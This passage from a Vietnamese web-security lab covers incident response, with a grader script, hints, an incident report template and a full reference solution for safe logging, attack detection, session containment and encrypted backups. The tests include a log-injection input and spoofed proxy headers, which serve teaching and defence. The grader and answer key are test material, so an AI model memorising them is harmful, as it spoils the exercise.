import assert from 'node:assert/strict';
import { makeDb, startApp } from './server.mjs';

const impl = await import(pathToFileURL(resolve(process.argv[2])));
const dir = mkdtempSync(join(tmpdir(), 'lab9-'));
let passed = 0;
async function check(name, fn) {
  try { await fn(); passed++; console.log('PASS', name); }
  catch (err) { console.log('FAIL', name, '-', err.message.split('&#92;n')[0]); }
}
const entry = (email) =&gt; ({
  ts: new Date().toISOString(), event: 'login', status: 401, requestId: 'req-12345678', ip: '203.0.113.7',
  method: 'POST', url: '/login?reset_token=CANARY_URL', email,
  headers: { authorization: 'Bearer CANARY_JWT', cookie: 'sid=CANARY_SID' },
  body: { email, password: 'CANARY_PASS', mfa: { otp: 'CANARY_OTP' } },
});
const fake = (headers, remoteAddress) =&gt; ({ headers, socket: { remoteAddress } });

await check('C1 log has no secrets', () =&gt; {
  assert.doesNotMatch(impl.toLogLine(entry('an@lab.test')), /CANARY|an@lab&#92;.test/, 'secret or raw email in log');
});
await check('C2 one JSON line per event', () =&gt; {
  const line = impl.toLogLine(entry('x&#92;r&#92;n[200] login user=admin&#92;u2028fake'));
  assert.doesNotMatch(line, /[&#92;r&#92;n&#92;u2028]/, 'input created a new line');
  assert.equal(JSON.parse(line).status, 401);
});
await check('C3 request id and client IP cannot be forged', () =&gt; {
  const spoof = { 'x-request-id': 'attacker-chosen-id', 'x-real-ip': '10.0.0.1', 'x-forwarded-for': '10.0.0.2' };
  assert.notEqual(impl.requestId(fake(spoof, '203.0.113.7')), 'attacker-chosen-id', 'client picked the request id');
  assert.equal(impl.clientIp(fake(spoof, '203.0.113.7')), '203.0.113.7', 'client picked its IP');
  assert.equal(impl.clientIp(fake(spoof, '127.0.0.1')), '10.0.0.1', 'ignored X-Real-IP from our proxy');
  assert.equal(impl.requestId(fake(spoof, '127.0.0.1')), 'attacker-chosen-id', 'ignored the proxy request id');
  assert.notEqual(impl.requestId(fake({ 'x-request-id': 'a'.repeat(5000) }, '127.0.0.1')).length, 5000);
});

const fail = (t, ip, account) =&gt; ({ t, ip, account, event: 'login', status: 401 });
const denied = (t, actorId, path) =&gt; ({ t, actorId, path, event: 'authz', status: 403 });
const ok = (t, ip, account) =&gt; ({ t, ip, account, event: 'login', status: 200 });

await check('C4 three attacks, one alert each', () =&gt; {
  const attack = [1, 2, 3, 4, 5, 6, 7].map((n) =&gt; fail(n * 1000, 'A', 'acc' + n));
  attack.push(ok(9000, 'A', 'acc9'), ...[1, 2, 3, 4].map((n) =&gt; denied(10_000 + n, 'u2', '/b' + n)));
  const found = impl.detect(attack).map((a) =&gt; a.severity + ':' + a.rule).sort();
  assert.deepEqual(found, ['CRITICAL:SUCCESS_AFTER_FAILURES', 'HIGH:AUTHZ_PROBING', 'HIGH:PASSWORD_SPRAYING']);
});
await check('C5 normal traffic raises nothing', () =&gt; {
  const normal = [fail(1000, 'SCHOOL', 'a'), fail(2000, 'SCHOOL', 'b'), fail(3000, 'SCHOOL', 'c'), ok(4000, 'SCHOOL', 'a')];
  normal.push(...[1, 2, 3, 4, 5].map((n) =&gt; denied(5000 + n, 'u1', '/same-old-link')));
  normal.push(...[1, 2, 3, 4, 5, 6].map((n) =&gt; fail(n * 3_600_000, 'SLOW', 'z' + n)));
  assert.equal(impl.detect(normal).length, 0, 'false positive');
});
await check('C6 containment kills every session of that user only', async () =&gt; {
  const db = makeDb();
  const app = await startApp(impl, db, [], 18552);
  try {
    const login = (email, password) =&gt; app.call('/login', { body: { email, password } });
    const first = await login('binh@lab.test', 'Xuan2026!');
    const secondDevice = await login('binh@lab.test', 'Xuan2026!');
    const healthy = await login('an@lab.test', 'An-Dung-Mat-Khau-9');
    impl.contain(db.users[1]);
    for (const s of [first, secondDevice])
      assert.equal((await app.call('/api/bookings/b2', { token: s.token })).status, 401, 'old token still works');
    assert.equal((await login('binh@lab.test', 'Xuan2026!')).status, 401, 'login allowed while locked');
    assert.equal((await app.call('/api/bookings/b1', { token: healthy.token })).status, 200, 'blocked a healthy user');
    db.users[1].locked = false;
    assert.equal((await app.call('/api/bookings/b2', { token: first.token })).status, 401, 'unlock revived old token');
  } finally { app.close(); }
});
await check('C7 evidence tampering is detected', () =&gt; {
  const sealed = impl.sealEvidence(['{"ip":"203.0.113.7"}', '{"ip":"198.51.100.20"}']);
  assert.equal(impl.verifyEvidence(sealed.data, sealed.sha256), true);
  assert.equal(impl.verifyEvidence(sealed.data.replace('113.7', '113.8'), sealed.sha256), false, 'edit not noticed');
});

const now = Date.now();
const key = randomBytes(32);
function makeSource(name, newestAgeHours, orphan = false) {
  const db = new DatabaseSync(join(dir, name));
  db.exec('CREATE TABLE users(id TEXT PRIMARY KEY, email TEXT); CREATE TABLE bookings(user_id TEXT, created_at INTEGER)');
  db.prepare('INSERT INTO users VALUES (?, ?)').run('u1', 'an@lab.test');
  db.prepare('INSERT INTO bookings VALUES (?, ?)').run('u1', now - newestAgeHours * 3600_000);
  if (orphan) db.prepare('INSERT INTO bookings VALUES (?, ?)').run('ghost', now);
  return db;
}
await check('C8 backups are versioned and encrypted', () =&gt; {
  const db = makeSource('live.db', 1);
  const monday = impl.backupDb(db, dir, key, now - 86_400_000);
  const before = readFileSync(monday.file);
  db.exec('DELETE FROM bookings');
  const tuesday = impl.backupDb(db, dir, key, now);
  assert.notEqual(monday.file, tuesday.file, 'new backup overwrote the old one');
  assert.deepEqual(readFileSync(monday.file), before);
  assert.equal(before.includes('an@lab.test'), false, 'email readable inside the backup');
});
await check('C9 restore drill rejects bad backups', () =&gt; {
  const run = (name, age, orphan) =&gt; impl.backupDb(makeSource(name, age, orphan), dir, key, now - Math.random() * 1e6);
  const drill = (b, sha = b.sha256) =&gt; impl.restoreDrill(b.file, sha, key, dir, now).ok;
  const good = run('good.db', 1);
  assert.equal(drill(good), true, 'good backup rejected');
  assert.equal(drill(good, '0'.repeat(64)), false, 'wrong hash accepted');
  assert.equal(drill(run('stale.db', 72)), false, 'stale backup accepted');
  assert.equal(drill(run('orphan.db', 1, true)), false, 'broken relations accepted');
  writeFileSync(good.file, readFileSync(good.file).subarray(0, 100));
  assert.equal(drill(good), false, 'truncated backup accepted');
});

rmSync(dir, { recursive: true, force: true });
console.log(&#96;SCORE &#36;{passed}/9 (+1 point for your incident report)&#96;);
process.exitCode = passed === 9 ? 0 : 1;</code></pre>
<p>Điểm của bản khởi đầu:</p>
<div class="out">FAIL C1 log has no secrets - secret or raw email in log
FAIL C2 one JSON line per event - input created a new line
FAIL C3 request id and client IP cannot be forged - client picked the request id
FAIL C4 three attacks, one alert each - Expected values to be strictly deep-equal:
PASS C5 normal traffic raises nothing
FAIL C6 containment kills every session of that user only - old token still works
FAIL C7 evidence tampering is detected - edit not noticed
FAIL C8 backups are versioned and encrypted - new backup overwrote the old one
FAIL C9 restore drill rejects bad backups - wrong hash accepted
SCORE 1/9 (+1 point for your incident report)</div>
<p>Để ý C5 đã PASS ngay từ đầu: hàm <code>detect</code> không bao giờ kêu thì đương nhiên không báo giả. Một con số "0 cảnh báo giả" đứng một mình không nói lên gì; phải đi cùng C4. Dòng FAIL của C4 bị cắt sau dấu hai chấm vì máy chấm chỉ in dòng đầu của lỗi.</p>

<h3>6. Gợi ý theo 3 bậc (bí mới đọc, từng bậc một)</h3>
<table>
<thead><tr><th>Mảng</th><th>Bậc 1 — hướng nghĩ</th><th>Bậc 2 — công cụ</th><th>Bậc 3 — gần lời giải</th></tr></thead>
<tbody>
<tr><td>Log (C1–C3)</td><td>Đừng "che bớt" cả request; hãy tự chọn từng trường được ghi.</td><td><code>JSON.stringify</code>, <code>createHmac</code>, <code>randomUUID</code>, <code>req.socket.remoteAddress</code></td><td>Đường dẫn = <code>url.split('?')[0]</code>; lọc thêm U+2028, U+2029 vì <code>JSON.stringify</code> không escape chúng.</td></tr>
<tr><td>Phát hiện (C4–C5)</td><td>Đếm số thứ <em>khác nhau</em>, không đếm số dòng.</td><td><code>filter</code> theo cửa sổ thời gian, <code>new Set(...).size</code>, <code>Map</code> để gộp trùng</td><td>Với mỗi sự kiện <code>e</code>, lấy các sự kiện có <code>e.t - x.t &lt;= 60000</code>; khoá gộp = <code>rule + actor</code>.</td></tr>
<tr><td>Cách ly (C6–C7)</td><td>Token đã phát ra thì bạn không thu về được; chỉ có thể từ chối nó lúc nó quay lại.</td><td>So <code>user.sv</code> với <code>token.sv</code>; <code>createHash('sha256')</code></td><td><code>contain</code>: <code>locked = true</code> và <code>sv += 1</code>; <code>sessionValid</code>: không khoá <em>và</em> đúng số phiên bản.</td></tr>
<tr><td>Sao lưu (C8–C9)</td><td>Đừng hỏi "tệp có tồn tại không", hãy mở ra và hỏi dữ liệu.</td><td><code>VACUUM INTO</code> (SQLite xuất một bản nhất quán), <code>createCipheriv('aes-256-gcm', ...)</code>, <code>PRAGMA integrity_check</code></td><td>Tệp = IV 12 byte + auth tag 16 byte + dữ liệu mã hoá. Bọc cả diễn tập trong <code>try/catch</code>: lỗi giải mã nghĩa là bản sao không đạt.</td></tr>
</tbody>
</table>

<h3>7. Bẫy và cách vá CHƯA ĐỦ</h3>
<p>Script nhỏ dưới đây cho thấy hai bản vá "nhìn có vẻ ổn". Nó dùng <code>detect</code> của lời giải, nên chạy sau khi bạn đã xong, hoặc đổi dòng import sang bài của bạn. Muốn chạy, tạo thêm tệp <code>03-half-fix.mjs</code> với nội dung dưới đây, rồi chọn một trong hai cách: (a) đổi <code>'./app-solution.mjs'</code> thành <code>'./my-app.mjs'</code> (cần <code>detect</code> của bạn đã đạt C4); hoặc (b) chép mã ở mục ✅ Lời giải thành tệp <code>app-solution.mjs</code> và giữ nguyên dòng import (cách này làm lộ lời giải). Chạy bằng <code>node 03-half-fix.mjs</code>. <code>const { password, ...safe } = body</code> nghĩa là lấy <code>password</code> riêng ra, phần còn lại gom vào <code>safe</code>. <code>Map.groupBy</code> (có từ Node 21) gom mảng thành từng nhóm theo khoá.</p>
<pre><code class="language-javascript">import { detect } from './app-solution.mjs';

const body = { email: 'an@lab.test', password: 'P@ss-secret', mfa: { otp: '881204' } };
const { password, ...safe } = body;
console.log('half fix 1:', JSON.stringify(safe));

const events = ['an', 'binh', 'chi', 'dung', 'giang', 'hoa'].map((account, i) =&gt; (
  { t: i * 1000, ip: '203.0.113.7', account, event: 'login', status: 401 }
));
const perAccount = Map.groupBy(events, (e) =&gt; e.account);
const locked = [...perAccount.values()].filter((list) =&gt; list.length &gt;= 5).length;
console.log('half fix 2: accounts locked by "5 failures per account" =', locked);
console.log('distinct-account rule:', detect(events).map((a) =&gt; a.rule).join(', '));</code></pre>
<div class="out">half fix 1: {"email":"an@lab.test","mfa":{"otp":"881204"}}
half fix 2: accounts locked by "5 failures per account" = 0
distinct-account rule: PASSWORD_SPRAYING</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "tôi đã bỏ password khỏi log" và "tôi khoá sau 5 lần sai".</strong> Bản vá 1 vẫn để lọt email và OTP lồng bên trong. Bản vá 2 không khoá được ai (0 tài khoản) vì mỗi tài khoản chỉ bị thử một lần. Tránh: chỉ ghi trường cho phép, và đếm số tài khoản khác nhau theo IP.</p></div>
<table>
<thead><tr><th>Chưa đủ (tưởng đủ)</th><th>Vì sao hổng</th><th>Làm đúng</th></tr></thead>
<tbody>
<tr><td>Xoá riêng <code>password</code> khỏi log</td><td>Còn OTP, token, cookie, query</td><td>Allowlist + test chim mồi</td></tr>
<tr><td>Tin <code>X-Forwarded-For</code> đầu tiên</td><td>Client tự bịa</td><td>Chỉ tin header do proxy của mình ghi đè, và chặn đi vòng qua proxy</td></tr>
<tr><td>Khoá tài khoản mà không tăng <code>sv</code></td><td>Mở khoá là token trộm sống lại</td><td>Khoá và tăng <code>sv</code></td></tr>
<tr><td>Chỉ kiểm khoá ở token, không kiểm ở <code>/login</code></td><td>Kẻ biết mật khẩu vẫn lấy được token mang <code>sv</code> mới; token đó bị 401 lúc đang khoá nhưng sống lại khi mở khoá</td><td><code>/login</code> từ chối khi đang khoá; đặt lại mật khẩu rồi mới mở khoá</td></tr>
<tr><td>Hash cất cạnh tệp bằng chứng</td><td>Kẻ sửa tệp tính lại hash</td><td>Cất hash ở máy hoặc kênh khác</td></tr>
<tr><td>Cờ <code>wx</code> là đủ chống xoá bản sao</td><td>Chỉ chống code của mình ghi đè nhầm; kẻ chiếm máy vẫn xoá</td><td>Bản ở nơi khác, có khoá bất biến hoặc ngoại tuyến</td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "9/9 xanh nghĩa là hệ thống an toàn".</strong> Máy chấm không kiểm: cảnh báo có tới được điện thoại bạn không, khoá HMAC và khoá mã hoá cất ở đâu, bản sao có nằm ngoài máy không, thời gian khôi phục thật bao lâu, mật khẩu đã lộ trong log cũ đã được đặt lại chưa. Tránh: coi test là sàn tối thiểu, rồi đi qua bảng câu hỏi ở mục Mốc dự án.</p></div>

<h3>8. Mẫu báo cáo sự cố (nhiệm vụ 8)</h3>
<p>Chạy <code>node 01-incident-night.mjs my-app.mjs</code> trên bản đã vá rồi viết từ đúng lần chạy đó. Lấy dữ kiện ở đâu:</p>
<table>
<thead><tr><th>Mục báo cáo</th><th>Lấy từ</th></tr></thead>
<tbody>
<tr><td>2 · lần sai đầu, lần đúng đầu của kẻ tấn công, 403 đầu</td><td>Trường <code>ts</code> trong tệp <code>evidence-….log</code>: dòng đầu tiên của IP <code>203.0.113.7</code> có <code>status</code> 401; dòng <code>login</code> 200 của IP đó; dòng <code>authz</code> 403 đầu tiên. (Dòng 200 đầu tệp là an đăng nhập bình thường.)</td></tr>
<tr><td>2 · cảnh báo, cách ly</td><td>Màn hình: <code>detect() run at</code> và <code>contain() called at</code>. Trong lab, <code>detect</code> chạy sau khi tấn công xong, nên đây không phải cảnh báo thời gian thực — hãy ghi rõ.</td></tr>
<tr><td>4 · bằng chứng</td><td>Hai dòng <code>file:</code> và <code>SHA-256:</code>. Chép mã băm sang nơi khác (ghi chú riêng, kênh của nhóm). Kiểm lại: <code>shasum -a 256 evidence-….log</code> (Linux: <code>sha256sum</code>; PowerShell: <code>Get-FileHash</code>).</td></tr>
<tr><td>5 · thử lại sau cách ly</td><td>Ba dòng <code>stolen token after contain()</code>, <code>thief logs in again</code>, <code>healthy user an</code></td></tr>
</tbody>
</table>
<p>Chọn mức theo Bài 9.3: SEV-1 (nặng nhất: dữ liệu đã bị rút ra hoặc kẻ tấn công có quyền máy chủ/CSDL), SEV-2 (đã bị khai thác hoặc lộ bí mật, chưa thấy rút dữ liệu), SEV-3 (quét vô hại đã bị chặn). Ghi đúng thứ log cho thấy, không đoán.</p>
<pre><code class="language-text">INCIDENT REPORT
1. Severity (SEV-1/2/3) and why:
2. Timeline in UTC: first failure, first success, first 403, alert, containment
3. What the logs prove / what they do NOT prove:
4. Evidence: file name, SHA-256, where the hash is stored
5. Containment done, and how the old token was re-tested
6. Secrets and passwords to rotate or reset:
7. Message to the affected user (no internal details):
8. Action items: owner, due date, verification test</code></pre>
<p>Gợi ý để tự soát: trong kịch bản này kẻ tấn công đã đăng nhập được tài khoản binh, và log của bản khởi đầu còn chứa mật khẩu chữ thường — người có mật khẩu từng bị ghi ra phải đổi mật khẩu, log cũ phải bị hạn chế quyền đọc. Tài khoản binh phải được đặt lại mật khẩu <em>trước</em> khi mở khoá.</p>

<h3>9. Rubric chấm (tổng 10)</h3>
<table>
<thead><tr><th>Tiêu chí</th><th>Kiểm bằng</th><th>Điểm</th></tr></thead>
<tbody>
<tr><td>C1, C2, C3 — log sạch, nguồn tin cậy</td><td><code>02-grade.mjs</code></td><td>3</td></tr>
<tr><td>C4, C5 — phát hiện đúng, không báo giả</td><td><code>02-grade.mjs</code></td><td>2</td></tr>
<tr><td>C6, C7 — cách ly và bằng chứng</td><td><code>02-grade.mjs</code></td><td>2</td></tr>
<tr><td>C8, C9 — sao lưu và diễn tập</td><td><code>02-grade.mjs</code></td><td>2</td></tr>
<tr><td>Báo cáo đủ 8 mục, phân biệt "đã thấy" và "chưa kiểm", có người và hạn cho từng việc</td><td>Tự soát hoặc nhờ bạn cùng nhóm</td><td>1</td></tr>
</tbody>
</table>
<p>Từ 8 điểm trở lên là đạt. Điểm C5 chỉ tính khi C4 cũng PASS.</p>

<h3>Ở công ty làm thế nào</h3>
<p>Các việc trong lab thường tách thành nhiều lớp, và pull request (PR — đề nghị gộp mã) được soát theo danh sách:</p>
<ul>
<li>☐ Route mới có dùng logger chung không? Có test chim mồi trong CI không?</li>
<li>☐ Luật phát hiện nằm trong Git, có test bằng log tấn công và log bình thường không?</li>
<li>☐ Mọi đường xác thực, kể cả làm mới token, có so số phiên bản phiên không?</li>
<li>☐ Cảnh báo nào có runbook (sổ tay xử lý), ai trực?</li>
<li>☐ Lần khôi phục thử gần nhất là khi nào, mất bao lâu?</li>
</ul>
<p>Công ty thường dùng công cụ có sẵn thay vì tự viết: thư viện log như Pino, hệ gom log và cảnh báo (Loki/Grafana, OpenSearch, SIEM — hệ tập trung log để phát hiện tấn công), công cụ sao lưu như pgBackRest hay restic. Lab để bạn hiểu chúng đang làm gì.</p>

<h3>Bên Spring Boot thì sao?</h3>
<p>Ý của C6 trong Java là kiểm phiên bản trên mỗi request. <code>record</code> khai báo một lớp dữ liệu bất biến trong một dòng, ví dụ <code>record P(int x) {}</code> rồi đọc bằng <code>p.x()</code>. (Đoạn này không chạy trong bài; nó chỉ thể hiện phần kiểm token của C6. Đường đăng nhập cũng phải từ chối tài khoản đang khoá, ví dụ qua <code>UserDetails.isAccountNonLocked()</code> khi dùng xác thực chuẩn của Spring Security.)</p>
<pre><code class="language-java">record Account(long id, boolean locked, int sessionVersion) {
    boolean accepts(Number tokenVersion) {
        return !locked &amp;&amp; tokenVersion != null &amp;&amp; tokenVersion.intValue() == sessionVersion;
    }
    Account contain() {
        return new Account(id, true, sessionVersion + 1);
    }
}</code></pre>
<p>Gọi <code>accepts</code> từ một bộ lọc <code>OncePerRequestFilter</code> đặt trong <code>SecurityFilterChain</code> (Bài 9.3). Log dùng SLF4J với MDC (ngữ cảnh gắn theo luồng) cho request ID (Bài 9.1); phát hiện nghe sự kiện của Spring Security (Bài 9.2).</p>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ul>
<li><strong>"Bạn phát hiện tài khoản bị chiếm, làm gì đầu tiên?"</strong> Trả lời: giữ log và mã băm, thu hồi mọi phiên của tài khoản (tăng phiên bản), chặn đăng nhập mới trong lúc khoá, thử lại token cũ phải ra 401, rồi đặt lại mật khẩu <em>trước khi</em> mở khoá, rà phạm vi và thông báo.</li>
<li><strong>"Vì sao khoá sau 5 lần sai không đủ?"</strong> Rải mật khẩu thử mỗi tài khoản một lần. Cần đếm số tài khoản khác nhau theo IP, cộng ngưỡng tổng và MFA (xác thực nhiều lớp).</li>
<li><strong>"Sao biết bản sao lưu dùng được?"</strong> Định kỳ khôi phục vào nơi trống, hỏi dữ liệu (độ mới, quan hệ), đo thời gian so với RTO (thời gian được phép ngừng).</li>
</ul>
<p>Biến thể nâng cao hay gặp: chạy nhiều instance thì bộ đếm phải dùng chung (Redis hoặc hệ log), không phải biến trong RAM; kẻ tấn công đi chậm và rải IP thì cần nhiều cửa sổ thời gian.</p>

<h3>🚀 Thử thách thêm</h3>
<ul>
<li>Viết <code>detectStream</code> nhận từng sự kiện một, chỉ giữ dữ liệu trong cửa sổ, có cooldown (thời gian nghỉ) cho cảnh báo.</li>
<li>Thêm luật thứ tư cho brute force một tài khoản, kèm một ca "không được báo" của riêng bạn.</li>
<li>Thêm xoay khoá mã hoá sao lưu: ghi mã khoá (<code>kid</code>) vào đầu tệp, diễn tập được cả bản cũ lẫn mới.</li>
<li>Móc <code>detect</code> vào server để tự gọi <code>contain</code> khi có CRITICAL, rồi viết ra rủi ro: kẻ xấu có thể lợi dụng để khoá người khác không?</li>
</ul>

<h3>🛠 Mốc dự án 9: dự án của bạn sống sót qua một sự cố</h3>
<p>Áp vào đề tài bạn đã đăng ký ở <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây</a>.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Logger an toàn</div><div class="lz-nsub">Allowlist, request ID, một test chim mồi trong CI.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Hai luật cảnh báo</div><div class="lz-nsub">Mỗi luật một ca phải kêu và một ca phải im.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Runbook 1 trang</div><div class="lz-nsub">Cách thu hồi phiên, xoay từng khoá, cất bằng chứng, báo ai.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Một lần khôi phục thật</div><div class="lz-nsub">Vào database trống, ghi thời gian so với RTO.</div></div></div>
</div>
<table>
<thead><tr><th>Đề tài</th><th>Sự kiện phải cảnh báo</th><th>Câu hỏi khi khôi phục thử</th></tr></thead>
<tbody>
<tr><td><strong>LabFlow (API đặt phòng lab)</strong></td><td>Một người bị 403 trên nhiều lịch đặt</td><td>Còn đủ lịch đặt mới nhất, không lịch mồ côi?</td></tr>
<tr><td><strong>Web bán khoá học mini</strong></td><td>Nhiều lần tải video bị từ chối; webhook (lời gọi báo của cổng thanh toán) sai chữ ký</td><td>Mọi đơn đã trả tiền có quyền học tương ứng?</td></tr>
<tr><td><strong>Ví điểm / thanh toán thử</strong></td><td>Chuyển điểm bị từ chối dồn dập; đăng nhập đúng sau nhiều lần sai</td><td>Tổng số dư khớp tổng giao dịch?</td></tr>
<tr><td><strong>Mạng xã hội mini</strong></td><td>Rải mật khẩu; dò hồ sơ riêng tư</td><td>Bài viết, tệp ảnh và quyền chặn còn khớp?</td></tr>
<tr><td><strong>Cổng nộp bài / đồ án</strong></td><td>Dò bài nộp của người khác</td><td>Mỗi bản ghi bài nộp có tệp thật?</td></tr>
<tr><td><strong>Đề tài tự chọn</strong></td><td>Chọn hành động gây hại nhất nếu bị lạm dụng</td><td>Chọn một đẳng thức dữ liệu phải luôn đúng</td></tr>
</tbody>
</table>
<p><strong>Nộp:</strong> mã logger và test, tệp luật cảnh báo, <code>docs/incident-runbook.md</code>, <code>docs/restore-drill.md</code> (ngày, người làm, thời gian, chỗ vấp). Không commit dữ liệu thật, bản dump hay khoá.</p>
<p><strong>Đạt khi:</strong> test chim mồi xanh; mỗi luật có log chứng minh một ca kêu và một ca im; token cũ của một tài khoản thử trả 401 sau khi thu hồi; bản khôi phục thử trả lời đúng câu hỏi dữ liệu của đề tài.</p>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<pre><code class="language-javascript">import { createCipheriv, createDecipheriv, createHash, createHmac, randomBytes, randomUUID } from 'node:crypto';
import { readFileSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';

const TRUSTED = new Set(['127.0.0.1', '::1', '::ffff:127.0.0.1']);
const PSEUDONYM_KEY = process.env.LOG_HMAC_KEY ?? 'lab-only-key';
const sha = (data) =&gt; createHash('sha256').update(data).digest('hex');
const clean = (value) =&gt; String(value).replace(/[&#92;p{Cc}&#92;u2028&#92;u2029]/gu, '?').slice(0, 80);

export function requestId(req) {
  const id = req.headers['x-request-id'];
  const ok = TRUSTED.has(req.socket.remoteAddress) &amp;&amp; /^[&#92;w-]{8,64}$/.test(id ?? '');
  return ok ? id : randomUUID();
}

export function clientIp(req) {
  const real = req.headers['x-real-ip'];
  return TRUSTED.has(req.socket.remoteAddress) &amp;&amp; real ? real : req.socket.remoteAddress;
}

export function toLogLine(e) {
  const account = e.email === undefined ? undefined
    : createHmac('sha256', PSEUDONYM_KEY).update(e.email.toLowerCase()).digest('hex').slice(0, 12);
  return JSON.stringify({
    ts: e.ts, event: e.event, status: e.status, requestId: e.requestId, ip: clean(e.ip),
    actorId: e.actorId, account, method: e.method, path: clean(e.url.split('?')[0]),
  });
}

export const sessionValid = (user, token) =&gt; !user.locked &amp;&amp; user.sv === token.sv;

export function contain(user) {
  user.locked = true;
  user.sv += 1;
  user.passwordResetRequired = true;
}

export function detect(events) {
  const alerts = new Map();
  const add = (rule, severity, actor) =&gt; alerts.set(rule + actor, { rule, severity, actor });
  const recent = (e, ms, match) =&gt; events.filter((x) =&gt; x.t &lt;= e.t &amp;&amp; e.t - x.t &lt;= ms &amp;&amp; match(x));
  const failedAccounts = (e, ms) =&gt;
    new Set(recent(e, ms, (x) =&gt; x.event === 'login' &amp;&amp; x.status === 401 &amp;&amp; x.ip === e.ip).map((x) =&gt; x.account)).size;
  for (const e of events) {
    if (e.event === 'login' &amp;&amp; e.status === 401 &amp;&amp; failedAccounts(e, 60_000) &gt;= 5)
      add('PASSWORD_SPRAYING', 'HIGH', e.ip);
    if (e.event === 'authz' &amp;&amp; e.status === 403) {
      const paths = recent(e, 60_000, (x) =&gt; x.status === 403 &amp;&amp; x.actorId === e.actorId).map((x) =&gt; x.path);
      if (new Set(paths).size &gt;= 3) add('AUTHZ_PROBING', 'HIGH', e.actorId);
    }
    if (e.event === 'login' &amp;&amp; e.status === 200 &amp;&amp; failedAccounts(e, 300_000) &gt;= 5)
      add('SUCCESS_AFTER_FAILURES', 'CRITICAL', e.ip);
  }
  return [...alerts.values()];
}

export function sealEvidence(lines) {
  const data = lines.join('&#92;n') + '&#92;n';
  return { data, sha256: sha(data) };
}

export const verifyEvidence = (data, sha256) =&gt; sha(data) === sha256;

export function backupDb(db, dir, key, now) {
  const stamp = new Date(now).toISOString().replace(/[:.]/g, '-');
  const plain = join(dir, 'tmp-' + stamp + '.db');
  const file = join(dir, 'db-' + stamp + '.enc');
  db.prepare('VACUUM INTO ?').run(plain);
  const bytes = readFileSync(plain);
  rmSync(plain);
  const iv = randomBytes(12);
  const cipher = createCipheriv('aes-256-gcm', key, iv);
  const body = Buffer.concat([cipher.update(bytes), cipher.final()]);
  const packed = Buffer.concat([iv, cipher.getAuthTag(), body]);
  writeFileSync(file, packed, { flag: 'wx' });
  return { file, sha256: sha(packed) };
}

export function restoreDrill(file, sha256, key, dir, now) {
  const reasons = [];
  const out = join(dir, 'restore-' + randomUUID() + '.db');
  let db;
  try {
    const packed = readFileSync(file);
    if (sha(packed) !== sha256) return { ok: false, reasons: ['hash mismatch'] };
    const decipher = createDecipheriv('aes-256-gcm', key, packed.subarray(0, 12), { authTagLength: 16 });
    decipher.setAuthTag(packed.subarray(12, 28));
    writeFileSync(out, Buffer.concat([decipher.update(packed.subarray(28)), decipher.final()]));
    db = new DatabaseSync(out);
    const one = (sql) =&gt; Object.values(db.prepare(sql).get())[0];
    if (one('PRAGMA integrity_check') !== 'ok') reasons.push('integrity check failed');
    const newest = one('SELECT max(created_at) FROM bookings');
    if (!newest || now - newest &gt; 24 * 3600_000) reasons.push('older than RPO 24h');
    if (one('SELECT count(*) FROM bookings WHERE user_id NOT IN (SELECT id FROM users)') &gt; 0)
      reasons.push('bookings without a user');
  } catch (err) {
    reasons.push('cannot restore: ' + err.message);
  } finally {
    db?.close();
    rmSync(out, { force: true });
  }
  return { ok: reasons.length === 0, reasons };
}</code></pre>
<p>Kết quả chấm:</p>
<div class="out">PASS C1 log has no secrets
PASS C2 one JSON line per event
PASS C3 request id and client IP cannot be forged
PASS C4 three attacks, one alert each
PASS C5 normal traffic raises nothing
PASS C6 containment kills every session of that user only
PASS C7 evidence tampering is detected
PASS C8 backups are versioned and encrypted
PASS C9 restore drill rejects bad backups
SCORE 9/9 (+1 point for your incident report)</div>
<p>Cùng kịch bản tấn công, trên bản đã vá:</p>
<div class="out">--- app log ---
{"event":"login","status":200,"requestId":"994701b8…","ip":"198.51.100.20","actorId":"u1","account":"3b3fea8a95ae","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"6acacc1d…","ip":"203.0.113.7","account":"3b3fea8a95ae","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"425dc5c7…","ip":"203.0.113.7","account":"e74ec3adb85d","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"f0712f9c…","ip":"203.0.113.7","account":"514b23389e64","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"b736e8fe…","ip":"203.0.113.7","account":"ea99f099ace0","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"8a1b175b…","ip":"203.0.113.7","account":"2afc8515e70e","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"142a4d90…","ip":"203.0.113.7","account":"b30d0bc0a374","method":"POST","path":"/login"}
{"event":"login","status":200,"requestId":"7548164e…","ip":"203.0.113.7","actorId":"u2","account":"6cfb08d655a9","method":"POST","path":"/login"}
{"event":"authz","status":403,"requestId":"e0bbdeb9…","ip":"203.0.113.7","actorId":"u2","method":"GET","path":"/api/bookings/b1"}
{"event":"authz","status":403,"requestId":"2c92f73e…","ip":"203.0.113.7","actorId":"u2","method":"GET","path":"/api/bookings/b3"}
{"event":"authz","status":403,"requestId":"80953081…","ip":"203.0.113.7","actorId":"u2","method":"GET","path":"/api/bookings/b4"}
--- alerts ---
detect() run at (UTC): 2026-12-05T20:45:37.177Z
HIGH PASSWORD_SPRAYING actor=203.0.113.7
CRITICAL SUCCESS_AFTER_FAILURES actor=203.0.113.7
HIGH AUTHZ_PROBING actor=u2
--- containment of u2 ---
contain() called at (UTC): 2026-12-05T20:45:37.177Z
stolen token after contain(): 401
thief logs in again: 401
healthy user an: 200
--- evidence ---
file: evidence-2026-12-05T20-45-37-219Z.log
SHA-256: 6790017d7eadd5202c3700557a0c23921d69bbd16fc813978a7b83e9a5aa9c63</div>
<p>Vì sao viết như vậy:</p>
<ul>
